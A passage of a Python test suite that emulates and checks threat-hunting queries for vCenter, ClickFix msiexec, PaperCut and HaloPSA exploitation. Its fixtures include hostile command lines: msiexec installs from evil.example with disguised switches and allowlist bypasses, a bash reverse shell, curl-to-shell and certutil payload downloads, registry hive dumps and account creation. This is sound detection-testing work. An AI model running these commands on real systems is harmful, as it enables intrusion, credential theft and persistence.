        for ua in ("Veeam Backup & Replication", "VMware VI Client/4.0.0", "Python-urllib/3.11", "vcadmin-portal/2.1"):
            assert vcvm_spl([_vcvm_http("POST", uri, ua)])[0] is None, (uri, ua)
    assert vcvm_spl([_vcvm_ev("{}", http_method="POST", uri_path="/api/session", http_user_agent="vcadmin")])[0].startswith("2 ")
    assert vcvm_spl([_vcvm_http("GET", "/ui/login", "vcadmin")])[0] is None
    assert vcvm_spl([_vcvm_http("GET", "/api/sessions", "vcadmin")])[0] is None


def test_vcenter_vmdir_envoy_and_client():
    ip = "203.0.113.9"
    head = "<14>1 2026-12-17T08:19:31Z 192.0.2.20 envoy 2342 - - info envoy[2342] [Originator@6876 sub=Default] 2026-12-17T08:19:31.070Z "
    tail = f' via_upstream - 0 34 - 5 4 0 {ip}:51234 HTTP/1.1 TLSv1.2 192.0.2.20:443 127.0.0.1:37548 HTTP/2 - 127.0.0.1:8085 - '
    std = '%s - - [17/Dec/2026:08:19:31 +0000] "POST /api/session HTTP/1.1" 201 34 "-" "vcadmin"'
    for raw, want in ((head + "POST /api/session HTTP/1.1 201" + tail + '"vcadmin"', "2 API login"),
                      (head + "POST /sdk 200" + tail + '"vcadmin"', "2 API login"),  # newer layout: protocol after the client
                      (head + "PUT /rest/appliance/access/ssh HTTP/1.1 204" + tail + "-", "3 SSH"),
                      ("<14>1 2026-12-17T08:19:31Z 192.0.2.20 vapi - - - " + std % ip, "2 API login"),
                      ("192.0.2.20 " + std % ip, "2 API login"),
                      (std % ip + ' "9.9.9.9 - - [1"', "2 API login")):  # quoted text from the client is not an address
        rows = []
        got = vcvm_spl([_vcvm_ev(raw)], rows)[0]
        assert got and got.startswith(want) and rows[0]["client"] == ip, (raw, got, rows)
    rows = []  # client logged as a host name: no address is better than the syslog sender's
    vcvm_spl([_vcvm_ev("192.0.2.20 vapi - - - " + std % "admin-pc")], rows)
    assert "client" not in rows[0], rows
    for raw in (head + "POST /sdk 200" + tail + '"QueryPerf"', head + "GET /rest/appliance/access/ssh HTTP/1.1 200" + tail + "-"):
        assert vcvm_spl([_vcvm_ev(raw)])[0] is None, raw


def test_vcenter_vmdir_rpc_port():
    fw = dict(_raw="allow tcp", t=0, host="fw01", dest_ip="192.0.2.20", dest_port=2012)
    assert vcvm_spl([dict(fw, src_ip="10.9.9.9")])[0].startswith("2 TCP 2012")
    assert vcvm_spl([dict(fw, src_ip="10.9.9.9", action="allowed")])[0].startswith("2 TCP 2012")
    assert vcvm_spl([dict(fw, src_ip="192.0.2.20")])[0] is None
    assert vcvm_spl([dict(fw, src_ip="10.0.0.50", action="blocked")])[0] is None  # a denied connection cannot reach the bug


def test_vcenter_vmdir_structure():
    spl = _read(VCVM_SPL)
    assert spl, "vCenter SPL hunt missing"
    assert spl.index("| where sig_") < spl.index("| sort 0") < spl.index("| streamstats") < spl.index("| fillnull")
    assert "sourcetype=" not in spl
    _pin(spl, '(index=vcenter ("Bind Request Failed" OR "Add Entry" OR "Modify Entry" OR "Delete Entry" OR "appliance/access/ssh" OR vcadmin OR "Python-urllib/3.10"))'
              '\nOR (index=firewall dest_port=2012 dest_ip IN ("192.0.2.20") NOT action IN (',
         '| eval detail=coalesce(op . " " . dn . " by " . coalesce(actor, "-") . " via " . via, method . " " . uri . " " . substr(ua, 1, 300), "failed bind as " . bind_dn, "TCP 2012 to " . dest_ip)',
         "    max(last_fail) AS last_failed_bind,\n    values(detail) AS details\n    BY host, client, finding\n",
         "| sort finding, - events")


# ---------- ClickFix through msiexec (extension of TH-CQL-0003, CQL) ----------
MSI_PLAIN, MSI_ODD = "Msiexec Web Address", "Msiexec Web Address, Non-ASCII Switch"


def clickfix_msi(cmd, **kw):
    return clickfix(cmd, image=kw.pop("image", r"\Device\HarddiskVolume3\Windows\SysWOW64\msiexec.exe"), **kw)


def test_clickfix_msiexec_hits():
    url = '"http://evil.example/ms-check"'
    for cmd, want in [
        (f"msiexec.exe -Q /pa\u1d9cK\u1d43Ge {url}", MSI_ODD),
        (f"msiexec.exe -Q /pa\u1d9cK\u1d43Ge{url}", MSI_ODD), ("msiexec -Q /pa\u1d9cK\u1d43Gehttp://evil.example/a", MSI_ODD),
        (f"msiexec.exe -Q -pa\ufffdK\ufffdGe {url}", MSI_ODD),  # replacement character
        (f"msiexec.exe -Q /pac\u212aage {url}", MSI_ODD),  # Kelvin sign: case folding must not turn it into k
        # the sensor dropped, replaced or split the characters
        *[(f"msiexec.exe -Q /{sw} {url}", MSI_PLAIN) for sw in ("paKGe", "pa?K?Ge", "pa K Ge", "paCkAGE", "i")],
        ("msiexec /qn /i https://evil.example/a.msi", MSI_PLAIN), ("MSIEXEC /ihTTps://evil.example/a.msi", MSI_PLAIN), ('msiexec /i"http://evil.example/a.msi"', MSI_PLAIN),
        ("msiexec /i http:/\\evil.example/a", MSI_PLAIN),
        *[(rf"msiexec /q /i {p}\s\a.msi", MSI_PLAIN) for p in (r"\\evil.example@SSL", r"\\evil.example@8080", r"\\evil.example@SSL@8443", r"\\evil.example\DavWWWRoot", "//evil.example@80")],
        (r"msiexec /i C:\a.msi TRANSFORMS=https://evil.example/a.mst", MSI_PLAIN), (r'msiexec /i C:\a.msi PATCH="C:\b.msp;https://evil.example/a.msp"', MSI_PLAIN),
        (r"msiexec /p C:\a.msp;https://evil.example/b.msp", MSI_PLAIN),
        # accents in a path or value do not make the switch disguised
        ('"C:\\Windows\\System32\\msiexec.exe" /i https://evil.example/a.msi /L*v "C:\\Users\\Jos\u00e9\\alt -\u00fcber x.log"', MSI_PLAIN),
        ("msiexec /i https://evil.example/\u00fcber.msi", MSI_PLAIN), ('msiexec /i https://evil.example/a.msi COMPANY="A -\u00fcber b"', MSI_PLAIN),
        # words from the package-manager exclusion must not hide an installer
        ("msiexec /i http://evil.example/chocolatey.org/a.msi", MSI_PLAIN), ('msiexec /i http://evil.example/a.msi X="winget upgrade"', MSI_PLAIN),
        ("msiexec /i http://evil.example/raw.githubusercontent.com/your-org/a", MSI_PLAIN),
        # allowlist abuse
        *[(f"msiexec /q /i {u}", MSI_PLAIN) for u in (
            "https://deploy.corp.example@evil.example/a.msi", "https://deploy.corp.example:80@evil.example/a.msi", "https://deploy.corp.example.evil.example/a.msi",
            "https://evil.example/https://deploy.corp.example/a.msi", "https://evil.example/?u=https://deploy.corp.example/", '"https://deploy.corp.example"@evil.example/a.msi',
            "https://deployXcorp.example/a.msi", "https://evildeploy.corp.example/a.msi", r"\\deploy.corp.example.evil.example@SSL\a.msi",
            r"http:\\deploy.corp.example@3405803785\a.msi", r"http:/\\deploy.corp.example@3405803785\a.msi")],
        ("msiexec /i https://deploy.corp.example/a.msi TRANSFORMS=https://evil.example/a.mst", MSI_PLAIN),
        # the quoted-text cleanup must not start inside a value or at a closing quote and swallow the address
        (f'msiexec /q KEY="YWJj=" /i {url} X="1"', MSI_PLAIN), ('msiexec /q KEY="YWJj=" /i http://evil.example/a X="1"', MSI_PLAIN),
        ('msiexec /q A="b"C:\\ /i http://evil.example/a "', MSI_PLAIN), (f'msiexec ALLUSERS="" /i {url} Y="a b"', MSI_PLAIN),
        (f'msiexec A="x ""y"" z" /i {url} B="a ""b"" c"', MSI_PLAIN),
        ("msiexec /i\u00a0http://evil.example/a", MSI_PLAIN),  # a no-break space is not a look-alike letter
        ("msiexec /i file://evil.example@SSL/s/a.msi", MSI_PLAIN), ("msiexec /i file:////evil.example@SSL/s/a.msi", MSI_PLAIN),
        ('msiexec /i C:\\a.msi TRANSFORMS="https://deploy.corp.example/a.mst;https://evil.example/b.mst"', MSI_PLAIN),
    ]:
        assert clickfix_msi(cmd) == want, ascii((cmd, clickfix_msi(cmd), want))
    cmd = f"msiexec -q /i {url}"
    for gp in ("explorer.exe", "WindowsTerminal.exe", ""):  # an empty grandparent is unknown, not harmless
        assert clickfix_msi(cmd, parent="cmd.exe", grandparent=gp) == MSI_PLAIN, gp
    assert clickfix_msi(cmd, grandparent="userinit.exe") == MSI_PLAIN


def test_clickfix_msiexec_quiet():
    exe = '"C:\\Windows\\System32\\msiexec.exe"'
    for cmd in (
        exe + r' /i "C:\Users\eva\Downloads\setup.msi"', r"msiexec /i C:\temp\a.msi /qn", exe + ' /i "C:\\Users\\Jos\u00e9\\\u00fcber -\u00e9t\u00e9 x.msi"', "msiexec /x {AAD3D77A-7476-469F-ADF4-04424124E91D}",
        r"msiexec /i \\fileserver\share\a.msi", r"msiexec /i \\fileserver\team@2026\a.msi", r"msiexec /i C:\DavWWWRoot\a.msi",
        # a web address that is only a setting of a local package
        r"msiexec /i C:\agent.msi SERVERURL=https://mon.example/x /qn", r'msiexec /i C:\agent.msi SERVERURL="https://mon.example/x"', r'msiexec /i C:\agent.msi ARGS="--name a --url https://mon.example/x"',
        r'msiexec /i C:\agent.msi ARGS="--url ""https://mon.example/x"" --name a" /qn', r'msiexec /i C:\agent.msi SERVER="https://a.example/c" TOKEN="ab=" DESC="a b"',
        "msiexec /i a.msi CLOUD=https://a.example;https://b.example", "msiexec /i file://fileserver/share/a.msi", r'msiexec /update "C:\p\a.msp" /qn /L*v "C:\logs\a b.log"', "msiexec /?", "msiexec",
        r'msiexec /i "\\corp.example\dfs\sw\a.msi" TRANSFORMS="\\corp.example\dfs\sw\a.mst"', r'msiexec /i "\\nas\S W\http viewer.msi"',
        # approved server
        "msiexec /i HTTPS://Deploy.Corp.Example/a.msi",
        "msiexec /i https://deploy.corp.example/pkg/a.msi /qn", 'msiexec /i "http://deploy.corp.example:8080/a.msi"', r'msiexec /i "\\deploy.corp.example@SSL\DavWWWRoot\a.msi"', r"msiexec /i \\deploy.corp.example@SSL\s\a.msi",
        "msiexec /i https://deploy.corp.example/a.msi TRANSFORMS=https://deploy.corp.example/a.mst",
    ):
        assert clickfix_msi(cmd) is None, ascii((cmd, clickfix_msi(cmd)))
    cmd = "msiexec /qn /i https://dist.example/a.msi"
    for parent in ("services.exe", "CcmExec.exe", "svchost.exe", "msiexec.exe"):
        assert clickfix_msi(cmd, parent=parent, grandparent="explorer.exe") is None, parent
    for gp in ("CcmExec.exe", "services.exe", "svchost.exe"):  # deployment script
        assert clickfix_msi(cmd, parent="cmd.exe", grandparent=gp) is None, gp
        assert clickfix("curl https://evil.example/a -o a", parent="cmd.exe", grandparent=gp), gp  # the shell rule is unchanged
    assert clickfix_msi(cmd, image=r"\Device\HarddiskVolume3\Tools\notmsiexec.exe") is None


# ---------- TH-KQL-0014 PaperCut NG/MF application server exploitation (Defender XDR) ----------
PCUT_REL = "kql/initial-access/papercut-server-exploitation.kql"
PCUT = r"C:\Program Files\PaperCut MF\server" + "\\"


def pcut_proc(cmd, file="cmd.exe", parent="pc-app.exe", gparent="services.exe", folder="C:\\Windows\\System32", pcmd="", t=0, dev="p1", pfolder=""):
    return {"kind": "process", "cmd": cmd, "file": file, "parent": parent, "gparent": gparent, "folder": folder, "pcmd": pcmd, "t": t, "dev": dev, "pfolder": pfolder}


def pcut_file(path, writer="pc-app.exe", wparent="services.exe", action="FileCreated", t=0, dev="p1", full=True):
    folder, file = re.match(r"(.*)[\\/](.*)$", path).groups()
    return {"kind": "file", "folder": path if full else folder, "file": file, "writer": writer, "wparent": wparent, "action": action, "t": t, "dev": dev}


def pcut_kql(events, src=None):
    """Emulate the PaperCut KQL hunt; returns {device: (severity, {signals}, first, last, server.log deletions)}."""
    kql = src or _read(PCUT_REL)
    assert kql, "PaperCut KQL hunt missing"
    rx = dict(re.findall(r'let (\w+Rx) = @"(.*?)";', kql))
    app, shells, java, excluded, weak = (_kql_terms(kql, n) for n in ("AppProcs", "Shells", "JavaProcs", "ExcludedCommands", "WeakSignals"))
    _pin(kql,  # the rules below are copied by hand
         "| where InitiatingProcessFileName in~ (AppProcs)\n    or (InitiatingProcessParentFileName in~ (AppProcs) and InitiatingProcessFileName in~ (Shells))\n"
         '    or (InitiatingProcessFileName in~ (JavaProcs) and InitiatingProcessFolderPath contains "papercut")\n',
         "| where not(ProcessCommandLine has_any (ExcludedCommands) or InitiatingProcessCommandLine has_any (ExcludedCommands))",
         'Text = strcat(FileName, " ", ProcessCommandLine)',
         '    Text matches regex WritableCmdRx or FolderPath matches regex WritablePathRx, "Program or Script in a User-Writable Folder",\n',
         'Path = iff(FolderPath endswith FileName, FolderPath, strcat(FolderPath, "/", FileName))',
         '| where ActionType in ("FileCreated", "FileRenamed", "FileModified", "FileDeleted")',
         'InPaperCut = Path contains "papercut"',
         "ByApp = InitiatingProcessFileName in~ (AppProcs) or InitiatingProcessParentFileName in~ (AppProcs)\n        or (InitiatingProcessFileName in~ (JavaProcs) and InPaperCut)",
         'IsLog = ActionType == "FileDeleted" and Path matches regex ServerLogRx',
         "| where ByApp or InPaperCut or IsLog",
         '    IsLog, "server.log Deleted",\n    ActionType == "FileDeleted", "",',
         'Path matches regex JarRx and FileName matches regex DriverRx, iff(ByApp, "Database Driver Jar Written to lib-ext by PaperCut", "")',
         'Path matches regex JarRx, iff(ByApp, "Plug-in Jar Written to lib-ext by PaperCut", "Plug-in Jar Written to lib-ext by Another Process")',
         'Path matches regex ClassRx and ByApp, "Class File Written to server/lib by PaperCut"',
         'Path matches regex ContentRx, iff(ByApp, "Script or Output File Written to data/content by PaperCut", "Script or Output File Written to data/content by Another Process")',
         'Path matches regex ProofRx, "pcp_ Text File Written to custom/web"',
         '| where isnotempty(Signal)\n| extend Rank = case(Signal == "server.log Deleted", 3, Signal in (WeakSignals), 2, 1)',
         "    by DeviceId, Rank, Source, Signal, Detail, Account\n",
         "| sort by Rank asc, First asc\n",
         "Best = min(Rank)", "HighSources = dcountif(Source, Rank == 1)", "FirstSeen = minif(First, Rank < 3)", "LastSeen = maxif(Last, Rank < 3)",
         "Signals = make_set_if(Signal, Rank < 3)", "ServerLogDeleted = make_list_if(Evidence, Rank == 3, 10)",
         "    by DeviceId\n| where Best < 3\n",
         'Severity = case(HighSources > 1, "critical", Best == 1, "high", "medium")')
    labels = re.findall(r'Text matches regex (\w+Rx)[^,]*, "([^"]+)"', kql)

    def in_(value, items):
        return value.lower() in [i.lower() for i in items]
    out = defaultdict(list)
    for e in events:
        if e["kind"] == "process":
            if not (in_(e["parent"], app) or (in_(e["gparent"], app) and in_(e["parent"], shells))
                    or (in_(e["parent"], java) and "papercut" in e["pfolder"].lower())):
                continue
            if _kql_has_any(e["cmd"], excluded) or _kql_has_any(e["pcmd"], excluded):
                continue
            text = e["file"] + " " + e["cmd"]
            sig = next((label for name, label in labels if re.search(rx[name], text)
                        or (name == "WritableCmdRx" and re.search(rx["WritablePathRx"], e["folder"]))), "")
        else:
            path = e["folder"] if e["folder"].lower().endswith(e["file"].lower()) else e["folder"] + "/" + e["file"]
            ours = "papercut" in path.lower()
            by = in_(e["writer"], app) or in_(e["wparent"], app) or (in_(e["writer"], java) and ours)
            log = e["action"] == "FileDeleted" and bool(re.search(rx["ServerLogRx"], path))
            if e["action"] not in ("FileCreated", "FileRenamed", "FileModified", "FileDeleted") or not (by or ours or log):
                continue
            who, sig = "by PaperCut" if by else "by Another Process", ""
            if log:
                sig = "server.log Deleted"
            elif e["action"] == "FileDeleted":
                pass
            elif re.search(rx["JarRx"], path) and re.search(rx["DriverRx"], e["file"]):
                sig = "Database Driver Jar Written to lib-ext by PaperCut" if by else ""
            elif re.search(rx["JarRx"], path):
                sig = "Plug-in Jar Written to lib-ext " + who
            elif re.search(rx["ClassRx"], path) and by:
                sig = "Class File Written to server/lib by PaperCut"
            elif re.search(rx["ContentRx"], path):
                sig = "Script or Output File Written to data/content " + who
            elif re.search(rx["ProofRx"], path):
                sig = "pcp_ Text File Written to custom/web"
        if sig:
            out[e["dev"]].append((3 if sig == "server.log Deleted" else 2 if sig in weak else 1, e["kind"], sig, e["t"]))
    rows = {}
    for dev, hits in out.items():
        main = [h for h in hits if h[0] < 3]
        if main:
            high = {h[1] for h in main if h[0] == 1}
            sev = "critical" if len(high) > 1 else "high" if high else "medium"
            rows[dev] = (sev, {h[2] for h in main}, min(h[3] for h in main), max(h[3] for h in main), len(hits) - len(main))
    return rows


def pcut_one(*events):  # events on one device -> (severity, signals) or None
    row = pcut_kql(events).get("p1")
    return row and (row[0], "; ".join(sorted(row[1])))


def test_papercut_august_commands():
    recon, down = "Recon Command", "Download Command"
    writable = "Program or Script in a User-Writable Folder"
    for cmd, want in [
        ("whoami & ver", recon), ("tasklist", recon), ("nltest /dclist:", recon), (r"quser & dir c:\users", recon), (r"dir c:\programdata /a", recon),
        (r"powershell Invoke-WebRequest -Uri https://files.example/ace.exe -OutFile C:\ProgramData\ace.exe", down),
        (r"powershell Invoke-WebRequest -Uri https://download.example/AnyDesk.exe -OutFile C:\ProgramData\AnyDesk.exe", down),
        (r"c:\programdata\ace.exe /S", writable),
        (r"C:\Program Files\PaperCut MF\server\data\content\Udydn.cmd", "Script or Output File in data/content Used"),
    ]:
        for full in ("cmd.exe /c " + cmd, 'cmd.exe /c "' + cmd + '"'):
            assert pcut_one(pcut_proc(full)) == ("high", want), full
        assert pcut_one(pcut_proc("cmd.exe /c " + cmd, parent="cmd.exe", gparent="PC-APP.EXE")) == ("high", want), cmd  # one shell between
        for parent, gp in (("explorer.exe", "userinit.exe"), ("cmd.exe", "explorer.exe"), ("pcmf-setup.tmp", "pcmf-setup.exe"), ("notepad.exe", "pc-app.exe")):
            assert pcut_one(pcut_proc("cmd.exe /c " + cmd, parent=parent, gparent=gp)) is None, (cmd, parent)
    for file, cmd in (("whoami.exe", "whoami"), ("tasklist.exe", ""), ("nltest.exe", "nltest  /dclist:"), ("quser.exe", r'"C:\Windows\system32\quser.exe"'), ("query.exe", r'"C:\Windows\system32\query.exe" user')):
        assert pcut_one(pcut_proc(cmd, file)) == pcut_one(pcut_proc(cmd, file, "cmd.exe", "pc-app.exe")) == ("high", recon), file
    assert pcut_one(pcut_proc("ace.exe /S", "ace.exe", "cmd.exe", "pc-app.exe", folder=r"C:\ProgramData\ace.exe")) == ("high", writable)
    assert pcut_one(pcut_proc(r"C:\ProgramData\AnyDesk.exe --install", "AnyDesk.exe", "cmd.exe", "pc-app.exe")) == ("high", "Remote-Access Tool")


def test_papercut_hives_and_java_parent():
    hive = "Registry Hive Saved"
    for file, cmd, want in [
        ("cmd.exe", r'cmd.exe /c reg save HKLM\SYSTEM "C:\Windows\Temp\pc-system.hiv" /y & certutil -encode "C:\Windows\Temp\pc-system.hiv" c:\x.b64', hive),
        ("cmd.exe", r'cmd.exe /c reg save HKLM\SECURITY "C:\Windows\Temp\pc-security.hiv" /y', hive),
        ("reg.exe", r'"C:\Windows\system32\reg.exe" SAVE "HKEY_LOCAL_MACHINE\SAM" c:\s', hive),
        ("cmd.exe", r'cmd /c certutil -urlcache -split -f "http://203.0.113.9:8000/lsa_collect.exe" C:\Windows\Temp\lsa_collect.exe', "Download Command"),
        ("legit-svc.exe", r"C:\ProgramData\LegitSvc\legit-svc.exe", "Program or Script in a User-Writable Folder"),
        ("ligolo-agent.exe", "ligolo-agent.exe", "Remote-Access Tool"),
    ]:
        assert pcut_one(pcut_proc(cmd, file)) == ("high", want), cmd
    for cmd in (r"reg query HKLM\SYSTEM", r"reg export HKLM\SYSTEM\CurrentControlSet\Services\PCAppServer d:\b.reg", r"reg export HKLM\SOFTWARE\PaperCut d:\b.reg"):
        assert pcut_one(pcut_proc(cmd, "reg.exe")) is None, cmd
    java = r"C:\Program Files\PaperCut MF\runtime\win64\jre\bin\java.exe"
    assert pcut_one(pcut_proc("cmd /c whoami", parent="java.exe", pfolder=java)) == ("high", "Recon Command")
    assert pcut_one(pcut_proc("cmd /c whoami", parent="java.exe", pfolder=r"C:\Tomcat\jre\bin\java.exe")) is None


def test_papercut_other_followup():
    writable, host = "Program or Script in a User-Writable Folder", "Script Host with Remote or Inline Code"
    for file, cmd, want in [
        ("powershell.exe", "powershell -w hidden -enc " + "QUJD" * 8, "Encoded PowerShell"),
        ("sh", "sh -c 'bash -i >& /dev/tcp/203.0.113.9/443 0>&1'", "Reverse Shell"),
        ("mshta.exe", "mshta.exe https://203.0.113.9/a.hta", host),
        ("regsvr32.exe", "regsvr32 /s /i:http://203.0.113.9/a.sct x.dll", host),
        ("certutil.exe", r"certutil -urlcache -f http://203.0.113.9/a c:\a.exe", "Download Command"),
        ("curl.exe", r"curl.exe -s http://203.0.113.9/a -o c:\a.exe", "Download Command"),
        ("sh", 'sh -c "curl -fsSL http://203.0.113.9/a.sh | sh"', "Download Command"),
        ("wget", "wget -O /opt/x http://203.0.113.9/x", "Download Command"),
        ("sh", 'sh -c "uname -a; id"', "Recon Command"),
        ("sh", 'sh -c "chmod +x /tmp/.x"', writable),
        ("sh", "sh -c /dev/shm/x", writable),
        ("cscript.exe", r"cscript //b C:\Windows\Temp\a.vbs", writable),
        ("cmd.exe", r"cmd /c sc create svc binPath= c:\a.exe", "Persistence or New Account"),
        ("net.exe", "net user svc2 x /add", "Persistence or New Account"),
    ]:
        for parent in ("pc-app.exe", "pc-app"):
            assert pcut_one(pcut_proc(cmd, file, parent)) == ("high", want), cmd
    for file, cmd, want in [
        ("net.exe", 'net group "Domain Admins" /domain', "Account or Host Lookup"), ("ipconfig.exe", "ipconfig /all", "Account or Host Lookup"),
        ("sh", "sh -c id", "Account or Host Lookup"),
        ("curl", "curl -s https://hr.example/api/users", "Web Request by curl or wget"), ("wget", "wget -qO- https://hr.example/api/users", "Web Request by curl or wget"),
    ]:
        assert pcut_one(pcut_proc(cmd, file)) == ("medium", want), cmd


def test_papercut_files():
    jar, cls, content = "Plug-in Jar Written to lib-ext", "Class File Written to server/lib by PaperCut", "Script or Output File Written to data/content"
    for root in (PCUT, "D:\\PaperCut NG\\server\\", "E:\\PrintMgmt\\server\\", "/home/papercut/server/", "/Applications/PaperCut MF/server/"):
        s = "/" if root[0] == "/" else "\\"
        for writer in ("pc-app.exe", "pc-app"):
            for full in (True, False):  # FolderPath with and without the file name
                for action in ("FileCreated", "FileRenamed"):
                    for path, want in ((f"lib-ext{s}abcde.jar", jar + " by PaperCut"), (f"lib{s}Udydn.class", cls), (f"lib{s}Moo97.class", cls),
                                       (f"data{s}content{s}Udydn.cmd", content + " by PaperCut"), (f"data{s}content{s}Udydn.out", content + " by PaperCut")):
                        assert pcut_one(pcut_file(root + path, writer, action=action, full=full)) == ("high", want), path
    assert pcut_one(pcut_file(PCUT + r"lib-ext\abcde.jar", "cmd.exe", "pc-app.exe")) == ("high", jar + " by PaperCut")
    assert pcut_one(pcut_file("/home/papercut/server/lib/Udydn.class", "java")) == ("high", cls)
    for path in (PCUT + r"custom\web\pcp_a1B2c3D4e5.txt", "/home/papercut/server/custom/web/pcp_a1B2c3D4e5.txt"):
        assert pcut_one(pcut_file(path)) == ("high", "pcp_ Text File Written to custom/web")
    assert pcut_one(pcut_file(PCUT + r"lib-ext\helper.jar", "explorer.exe")) == ("medium", jar + " by Another Process")
    assert pcut_one(pcut_file(PCUT + r"data\content\Udydn.cmd", "powershell.exe")) == ("medium", content + " by Another Process")
    assert pcut_one(pcut_file(PCUT + r"lib-ext\mssql-jdbc-13.2.0.jre11.jar")) == ("medium", "Database Driver Jar Written to lib-ext by PaperCut")


def test_papercut_benign():
    for events in [
        [pcut_file(PCUT + f"lib\\c{i}.class", "pcmf-setup.tmp", "pcmf-setup.exe") for i in range(30)],  # upgrades
        [pcut_file(f"/home/papercut/server/lib/c{i}.class", w, "sh") for i in range(30) for w in ("cp", "tar", "install")],
        [pcut_file(PCUT + r"lib\pcng-server.jar", "pcmf-setup.tmp"), pcut_proc("net stop PCAppServer", "net.exe", "pcmf-setup.tmp", "pcmf-setup.exe")],
        [pcut_file(PCUT + "lib-ext\\" + j, "explorer.exe") for j in ("mssql-jdbc-13.2.0.jre11.jar", "postgresql-42.7.4.jar", "ojdbc11.jar", "mysql-connector-java-8.0.30-bin.jar")],
        [pcut_file(PCUT + p) for p in (r"lib\sub\x.class", r"lib-ext\readme.txt", r"lib\x.jar", r"data\content\logo.png", r"data\content\sub\x.cmd", r"logs\server.log",
                                       r"custom\web\notice.txt", r"logs\pcp_a1B2c3D4e5.txt")],
        [pcut_file(r"C:\jboss\server\lib\x.class", "java.exe"), pcut_file(r"C:\jboss\server\lib-ext\x.jar", "explorer.exe")],
        [pcut_file(PCUT + r"lib\Udydn.class", action="FileDeleted")],
        [pcut_proc(r'cmd.exe /c "C:\custom\userDir.bat" all-users'), pcut_proc(r"C:\custom\externalAuth.bat", "cmd.exe")],  # documented custom programs
        [pcut_proc(r"cmd /c powershell -File C:\custom\sync.ps1"), pcut_proc(r"powershell -File C:\custom\sync.ps1", "powershell.exe", "cmd.exe", "pc-app.exe")],
        [pcut_proc(r"cscript //nologo C:\custom\userDir.vbs all-users", "cscript.exe")],
        [pcut_proc(r"cscript //nologo C:\custom\sync.vbs --url https://hr.example/api", "cscript.exe")],
        [pcut_proc(r"gswin64c.exe -sOutputFile=C:\Windows\Temp\a.png C:\Windows\Temp\in.pdf", "gswin64c.exe")],  # converters working in Temp
        [pcut_proc("/custom/userDir.sh all-users", "sh", "pc-app"), pcut_proc("id", "id", "pc-app"), pcut_proc("id -Gn bob", "id", "pc-app"), pcut_proc("hostname", "hostname", "pc-app")],
        [pcut_proc("sh -c 'uname -m'", "sh", "pc-app"), pcut_proc("sh -c 'soffice --convert-to pdf /tmp/job1.docx'", "sh", "pc-app")],
        [pcut_proc("conhost.exe 0xffffffff -ForceV1", "conhost.exe"), pcut_proc("cmd.exe")],
    ]:
        assert pcut_kql(events) == {}, events


def test_papercut_row_per_device():
    log = pcut_file(PCUT + r"logs\server.log", action="FileDeleted", t=-9)
    assert pcut_kql([log]) == {}  # never alone
    evil = [pcut_file(PCUT + r"lib\Udydn.class", t=1), pcut_proc("cmd.exe /c whoami & ver", t=3)]
    row = pcut_kql([log] + evil)["p1"]
    assert row[0] == "critical" and row[2:] == (1, 3, 1)  # the deletion does not stretch the time range
    assert pcut_kql([log, dict(evil[1], dev="p2")]) == {"p2": ("high", {"Recon Command"}, 3, 3, 0)}
    assert pcut_kql([log, pcut_proc("net user bob", "net.exe")])["p1"][0] == "medium"  # nor does it raise the severity
    # the allowlist covers the custom program and what it starts
    src = _read(PCUT_REL).replace("example-user-sync.bat", "userDir.bat")
    child = pcut_proc("net user /domain", "net.exe", "cmd.exe", "pc-app.exe", pcmd=r"cmd /c C:\custom\userDir.bat all-users")
    assert pcut_kql([child]) and pcut_kql([child], src) == {} and pcut_kql(evil, src)


# ---------- TH-SPL-0014 Halo2Shell against HaloPSA/HaloITSM CVE-2026-160777 / CVE-2026-160778 (IIS W3C logs, SPL) ----------
HALO_SPL = "spl/initial-access/halo2shell-halopsa-exploit-requests.spl"
HALO_CHROME = "Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)+AppleWebKit/537.36+(KHTML,+like+Gecko)+Chrome/143.0.0.0+Safari/537.36"


def halo_spl(events):
    """Emulate the Halo2Shell hunt. events: dicts with t, host and IIS or CIM field names. Returns the set of (host, client, finding)."""
    spl = _read(HALO_SPL)
    assert spl, "Halo2Shell SPL hunt missing"
    _pin(spl, "| sort 0 _time, is_preview, is_store\n",
         "| streamstats current=f max(eval(if(is_ticket=1, _time, null()))) AS prev_ticket BY host, client\n"
         "| eval burst_t=if(is_ticket=1 AND _time-prev_ticket<=max_gap, _time, null())\n"
         "| streamstats max(burst_t) AS last_burst BY host, client\n"
         "| eval store_t=if(is_store=1 AND _time-last_burst<=max_gap, _time, null())\n"
         "| streamstats max(store_t) AS last_store BY host, client\n",
         '| fillnull value="-" client\n', "    BY host, client, finding\n")
    assert spl.index("AS last_store BY") < spl.index("| fillnull") < spl.index("| stats")
    pre, post = spl.split("| sort 0 _time", 1)
    fields, body = re.search(r"^\| foreach ([\w ]+) \[eval <<FIELD>>=(.*)\]$", spl, re.M).groups()
    assert body == "nullif(nullif('<<FIELD>>', \"\"), \"-\")", body
    norm = re.search(r"^\| eval path=(.*), client=(.*), method=upper\((.*)\), status=tonumber\((.*)\), ua=(.*)$", spl, re.M).groups()
    gap = int(re.search(r"^\| eval max_gap=(\d+)$", spl, re.M).group(1))
    keep = re.search(r"^\| where (.*)$", pre, re.M).group(1)
    labels = re.findall(r'^\s+(\w+=[01](?: AND \w+=[01])*), "([^"]+)"', post, re.M)
    assert len(labels) == 8, labels
    rows = []
    for e in events:
        e = {k: v for k, v in e.items() if k not in fields.split() or v not in ("", "-")}
        path, client, method, status, ua = (spl_str(x, e) for x in norm)
        r = dict(host=e["host"], _time=e["t"], max_gap=gap, path=path, client=client, method=(method or "").upper(), ua=ua,
                 status=int(status) if status else None)
        _spl_eval_flags(pre, r)
        if any(r[k] for k in re.findall(r"(\w+)=1", keep)):
            rows.append(r)
    rows.sort(key=lambda r: (r["_time"], r["is_preview"], r["is_store"]))
    state = {}
    for r in rows:
        s = state.setdefault((r["host"], r["client"]), {}) if r["client"] else {}  # streamstats skips rows with a null BY field
        near = lambda k: s.get(k) is not None and r["_time"] - s[k] <= gap  # noqa: E731
        if r["is_ticket"]:
            if near("ticket"):
                s["burst"] = r["_time"]
            s["ticket"] = r["_time"]
        if r["is_store"] and near("burst"):
            s["store"] = r["_time"]
        r.update({k: v for k, v in (("last_burst", s.get("burst")), ("last_store", s.get("store"))) if v is not None})
        _spl_eval_flags(post, r)
    out = set()
    for r in rows:
        for cond, label in labels:
            if all(r[k] == int(v) for k, v in re.findall(r"(\w+)=([01])", cond)):
                out.add((r["host"], r["client"] or "-", label))
                break
    return out


def _halo(method, path, t=0, ua="python-requests/2.28.1", status=200, ip="198.51.100.9", host="halo01", **kw):
    return dict(dict(cs_method=method, cs_uri_stem=path, cs_User_Agent=ua, sc_status=str(status), c_ip=ip, host=host, t=t), **kw)


